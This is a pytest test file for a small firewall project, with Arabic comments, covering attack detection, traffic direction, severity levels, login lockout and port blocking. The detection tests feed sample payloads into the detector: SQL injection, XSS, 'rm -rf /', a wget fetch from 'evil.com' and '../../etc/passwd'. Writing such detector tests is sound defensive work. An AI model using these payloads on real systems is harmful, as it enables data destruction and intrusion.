"""
tests/test_firewall.py — Automated Tests لمشروع Mostafa Firewall
FIX #19

تشغيل:
    pip install pytest
    pytest tests/ -v
"""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import pytest


class TestDetectInjection:
    """اختبارات محرك كشف الهجمات"""

    def setup_method(self):
        from firewall import detect_injection
        self.detect = detect_injection

    def test_sql_union_select(self):
        found, cat = self.detect("GET /?id=1 UNION SELECT * FROM users HTTP/1.1")
        assert found is True and cat == "SQL Injection"

    def test_sql_select_from(self):
        found, cat = self.detect("SELECT username FROM users WHERE id=1")
        assert found is True and cat == "SQL Injection"

    def test_sql_drop_table(self):
        found, cat = self.detect("DROP TABLE users;")
        assert found is True and cat == "SQL Injection"

    def test_sql_or_1_equals_1(self):
        found, cat = self.detect("\' OR 1=1 --")
        assert found is True and cat == "SQL Injection"

    def test_sql_case_insensitive(self):
        found, cat = self.detect("SeLeCt * FrOm users")
        assert found is True and cat == "SQL Injection"

    def test_sql_url_encoded(self):
        """كشف URL encoding: %53elect = Select"""
        found, cat = self.detect("GET /?q=%53ELECT+*+FROM+users")
        assert found is True and cat == "SQL Injection"

    def test_xss_script_tag(self):
        found, cat = self.detect("<script>alert(\'xss\')</script>")
        assert found is True and cat == "XSS"

    def test_xss_onerror(self):
        found, cat = self.detect("<img src=x onerror=\"alert(1)\">")
        assert found is True and cat == "XSS"

    def test_xss_javascript_protocol(self):
        found, cat = self.detect("<a href=\"javascript:alert(1)\">click</a>")
        assert found is True and cat == "XSS"

    def test_cmd_rm(self):
        found, cat = self.detect("file.txt; rm -rf /")
        assert found is True and cat == "Command Injection"

    def test_cmd_wget(self):
        found, cat = self.detect("| wget http://evil.com/shell.sh")
        assert found is True and cat == "Command Injection"

    def test_path_traversal(self):
        found, cat = self.detect("../../etc/passwd")
        assert found is True and cat == "Path Traversal"

    def test_path_traversal_windows(self):
        found, cat = self.detect("..\\..\\windows\\system32")
        assert found is True and cat == "Path Traversal"

    def test_clean_normal_request(self):
        found, _ = self.detect("GET /index.html HTTP/1.1\r\nHost: example.com")
        assert found is False

    def test_clean_json_api(self):
        found, _ = self.detect('{"username": "john", "action": "login"}')
        assert found is False


class TestPacketDirection:
    """اختبارات تحديد اتجاه الباكت"""

    def setup_method(self):
        from firewall import get_packet_direction
        self.direction = get_packet_direction

    def test_inbound_external_to_local(self):
        assert self.direction("8.8.8.8", "192.168.1.6") == "INBOUND"

    def test_outbound_local_to_external(self):
        assert self.direction("192.168.1.6", "8.8.8.8") == "OUTBOUND"

    def test_local_loopback(self):
        assert self.direction("127.0.0.1", "127.0.0.1") == "LOCAL"

    def test_local_lan_traffic(self):
        assert self.direction("192.168.1.10", "192.168.1.1") == "LOCAL"

    def test_inbound_cloudflare(self):
        assert self.direction("1.1.1.1", "192.168.1.6") == "INBOUND"

    def test_private_range_10(self):
        assert self.direction("10.0.0.1", "10.0.0.2") == "LOCAL"


class TestClassifySeverity:
    """اختبارات تصنيف خطورة الأحداث"""

    def setup_method(self):
        from firewall import classify_severity
        self.classify = classify_severity

    def test_sql_injection_critical(self):
        assert self.classify("SQL Injection", "BLOCKED") == "CRITICAL"

    def test_command_injection_critical(self):
        assert self.classify("Command Injection", "BLOCKED") == "CRITICAL"

    def test_xss_high(self):
        assert self.classify("XSS", "BLOCKED") == "HIGH"

    def test_blocked_port_medium(self):
        assert self.classify("BLOCKED_PORT", "BLOCKED") == "MEDIUM"

    def test_allowed_always_info(self):
        assert self.classify("SQL Injection", "ALLOWED") == "INFO"
        assert self.classify("Clean Traffic", "ALLOWED") == "INFO"

    def test_unknown_reason_medium(self):
        assert self.classify("Something weird", "BLOCKED") == "MEDIUM"


class TestLoginLockout:
    """اختبارات server-side login lockout"""

    def setup_method(self):
        import sqlite3, tempfile
        self.db_fd, self.db_path = tempfile.mkstemp(suffix=".db")
        os.close(self.db_fd)
        conn = sqlite3.connect(self.db_path)
        conn.execute("""
            CREATE TABLE login_attempts (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT NOT NULL,
                ip_address TEXT NOT NULL,
                success INTEGER DEFAULT 0,
                attempted_at DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        conn.commit()
        conn.close()

        import auth
        self._orig_get_conn = auth._get_conn
        def patched_conn():
            conn = sqlite3.connect(self.db_path)
            conn.row_factory = sqlite3.Row
            return conn
        auth._get_conn = patched_conn

        from auth import is_locked_out, record_login_attempt
        self.is_locked_out = is_locked_out
        self.record = record_login_attempt

    def teardown_method(self):
        import auth
        auth._get_conn = self._orig_get_conn
        try: os.unlink(self.db_path)
        except: pass

    def test_no_attempts_not_locked(self):
        locked, remaining = self.is_locked_out("testuser", "1.2.3.4")
        assert locked is False and remaining == 0

    def test_under_max_not_locked(self):
        for _ in range(4):
            self.record("testuser", "1.2.3.4", success=False)
        locked, _ = self.is_locked_out("testuser", "1.2.3.4")
        assert locked is False

    def test_max_attempts_locked(self):
        for _ in range(5):
            self.record("testuser", "1.2.3.4", success=False)
        locked, remaining = self.is_locked_out("testuser", "1.2.3.4")
        assert locked is True and remaining > 0

    def test_different_ip_independent(self):
        for _ in range(5):
            self.record("testuser", "1.2.3.4", success=False)
        locked, _ = self.is_locked_out("testuser", "9.9.9.9")
        assert locked is False


class TestPortRuleEngine:
    """اختبارات Port Rule Engine"""

    def setup_method(self):
        from rules import is_port_blocked, set_port_rule_enabled
        self.is_blocked = is_port_blocked
        self.set_enabled = set_port_rule_enabled

    def test_telnet_blocked(self):
        blocked, severity, _ = self.is_blocked(23)
        assert blocked is True and severity == "HIGH"

    def test_rdp_blocked(self):
        blocked, severity, _ = self.is_blocked(3389)
        assert blocked is True and severity == "HIGH"

    def test_smb_blocked(self):
        blocked, _, _ = self.is_blocked(445)
        assert blocked is True

    def test_normal_port_allowed(self):
        blocked, _, _ = self.is_blocked(80)
        assert blocked is False
        blocked, _, _ = self.is_blocked(443)
        assert blocked is False

    def test_random_high_port_allowed(self):
        blocked, _, _ = self.is_blocked(52000)
        assert blocked is False

    def test_disable_rule_at_runtime(self):
        blocked, _, _ = self.is_blocked(445)
        assert blocked is True
        self.set_enabled(445, False)
        blocked, _, _ = self.is_blocked(445)
        assert blocked is False
        self.set_enabled(445, True)  # إعادة التفعيل


class TestIntegration:
    """اختبارات تكاملية"""

    def test_injection_to_severity_pipeline(self):
        from firewall import detect_injection, classify_severity
        found, category = detect_injection("UNION SELECT * FROM users")
        assert found is True
        severity = classify_severity(category, "BLOCKED")
        assert severity == "CRITICAL"

    def test_clean_traffic_pipeline(self):
        from firewall import detect_injection, classify_severity
        found, _ = detect_injection("GET /index.html HTTP/1.1")
        assert found is False
        severity = classify_severity("Clean Traffic", "ALLOWED")
        assert severity == "INFO"

    def test_direction_based_inspection(self):
        from firewall import get_packet_direction
        assert get_packet_direction("142.250.185.46", "192.168.1.6") == "INBOUND"
        assert get_packet_direction("192.168.1.6", "142.250.185.46") == "OUTBOUND"
